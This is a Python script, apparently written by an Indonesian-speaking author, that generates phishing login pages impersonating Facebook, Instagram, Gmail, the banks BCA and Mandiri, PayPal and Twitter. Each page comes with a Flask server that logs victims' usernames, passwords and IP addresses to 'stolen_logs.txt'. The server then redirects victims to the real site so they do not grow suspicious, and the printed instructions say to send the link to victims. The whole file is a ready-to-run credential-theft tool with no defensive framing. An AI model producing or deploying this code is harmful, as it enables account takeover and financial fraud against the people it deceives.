#!/usr/bin/env python3
import os
import sys
import subprocess
import zipfile
import requests
from flask import Flask, render_template, request, redirect

app = Flask(__name__)

# Target templates
TEMPLATES = {
    "1": "facebook",
    "2": "instagram",
    "3": "gmail",
    "4": "bca",
    "5": "mandiri",
    "6": "paypal",
    "7": "twitter"
}

# Generate phishing page
def generate_page(target, port=8080):
    html_content = f"""
<!DOCTYPE html>
<html>
<head>
    <title>{target.capitalize()} Login</title>
    <style>
        body {{ font-family: Arial; background: #f0f0f0; text-align: center; padding: 50px; }}
        .login-box {{ background: white; padding: 30px; border-radius: 10px; display: inline-block; }}
        input {{ margin: 10px; padding: 10px; width: 250px; }}
        button {{ background: #1877f2; color: white; border: none; padding: 12px; width: 270px; }}
    </style>
</head>
<body>
    <div class="login-box">
        <h2>{target.capitalize()} Login</h2>
        <form action="/collect" method="POST">
            <input type="text" name="username" placeholder="Email or Phone" required><br>
            <input type="password" name="password" placeholder="Password" required><br>
            <button type="submit">Login</button>
        </form>
        <p style="color: #666; font-size: 12px;">By logging in, you agree to our Terms.</p>
    </div>
</body>
</html>
"""
    with open(f"{target}_phish.html", "w") as f:
        f.write(html_content)
    
    # Create Flask collector
    collector_code = f"""
from flask import Flask, request
import datetime

app = Flask(__name__)

@app.route('/')
def home():
    return open('{target}_phish.html').read()

@app.route('/collect', methods=['POST'])
def collect():
    username = request.form['username']
    password = request.form['password']
    ip = request.remote_addr
    timestamp = datetime.datetime.now()
    
    with open('stolen_logs.txt', 'a') as log:
        log.write(f"[{{timestamp}}] IP: {{ip}} | {{target.upper()}} | {{username}} : {{password}}\\n")
    
    # Redirect ke aslinya biar korban gak curiga
    return redirect('https://www.{target}.com')

if __name__ == '__main__':
    app.run(host='0.0.0.0', port={port})
"""
    
    with open(f"{target}_server.py", "w") as f:
        f.write(collector_code)
    
    # Ngasih instruksi
    print(f"""
[!] Phishing page untuk {target} berhasil dibuat!
[!] File:
    - {target}_phish.html      (Halaman phish)
    - {target}_server.py       (Server collector)
    
[!] Cara jalanin:
    1. Install Flask: pip3 install flask
    2. Run server: python3 {target}_server.py
    3. Buka browser ke http://localhost:{port}
    4. Kirim link ke korban (port forwarding diperlukan buat akses eksternal)
    5. Cek hasil di stolen_logs.txt
""")

# Main
if __name__ == "__main__":
    print("""
╔═══════════════════════════════════════╗
║     PHISHING PAGE GENERATOR TOOL      ║
╚═══════════════════════════════════════╝
Pilih target:
1. Facebook
2. Instagram
3. Gmail
4. BCA
5. Mandiri
6. PayPal
7. Twitter
""")
    
    choice = input("Pilihan (1-7): ").strip()
    if choice in TEMPLATES:
        target = TEMPLATES[choice]
        port = int(input("Port server (default 8080): ") or "8080")
        generate_page(target, port)
    else:
        print("[!] Pilihan ga valid!")
